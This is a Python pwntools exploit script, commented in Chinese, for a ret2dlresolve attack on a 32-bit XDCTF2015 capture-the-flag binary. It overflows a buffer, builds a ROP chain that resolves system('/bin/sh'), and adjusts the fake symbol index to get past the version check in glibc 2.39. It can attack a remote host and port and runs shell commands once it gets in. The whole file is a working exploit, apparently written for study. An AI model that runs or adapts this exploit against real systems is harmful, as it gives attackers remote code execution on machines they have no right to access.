#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2dlresolve（pwntools 自动化版）—— 与 exp_manual.py 对比

思路：
    用 pwntools 的 ROP + Ret2dlresolvePayload 自动生成伪造的
    .rel.plt / .dynsym / .dynstr 与调用链，代码量只有手工版的 1/5。

关键差异（现代 glibc 的坑）：
    默认 data_addr 会让伪造符号的 sym_index 落在 versym 表越界处，
    Ubuntu 24.04 / glibc 2.39 的 _dl_fixup 在读取非零越界项时会解引用崩溃。
    这里把 data_addr 调到 dynsym + 16*650 - 8，使
        (data_addr + 8 - dynsym) / 16 == 650
    而 versym[650] 位于只读段之后的零填充页（值为 0），
    解析器得到 ndx=0 -> version=NULL，从而绕过版本检查。

运行前提：python3 + pwntools；32 位运行库。
用法：python3 exp_auto.py
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "main_partial_relro_32"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112
SYM_INDEX = 650            # 见文件头说明：让 versym 越界读到 0


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    dynsym = elf.get_section_by_name(".dynsym").header.sh_addr
    versym = elf.get_section_by_name(".gnu.version").header.sh_addr

    data_addr = dynsym + 16 * SYM_INDEX - 8
    log.info(f"data_addr={hex(data_addr)}  versym[{SYM_INDEX}]={elf.read(versym + 2 * SYM_INDEX, 2).hex()}")

    dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"], data_addr=data_addr)
    log.info(f"reloc_index={hex(dlresolve.reloc_index)}  chain_len={len(dlresolve.payload)}")

    rop = ROP(elf)
    rop.read(0, dlresolve.data_addr)      # read(0, data_addr, ...) 写入伪造结构
    rop.ret2dlresolve(dlresolve)          # 调用 .plt[0] + reloc_index
    log.info("ROP chain:\n" + rop.dump())

    payload = flat(b"A" * OFFSET, rop.chain())
    assert b"\n" not in payload

    io = start()
    io.recvuntil(b"Welcome to XDCTF2015~!")
    io.recvline()
    io.sendline(payload)
    time.sleep(0.3)
    io.send(dlresolve.payload)
    get_shell(io)


if __name__ == "__main__":
    main()
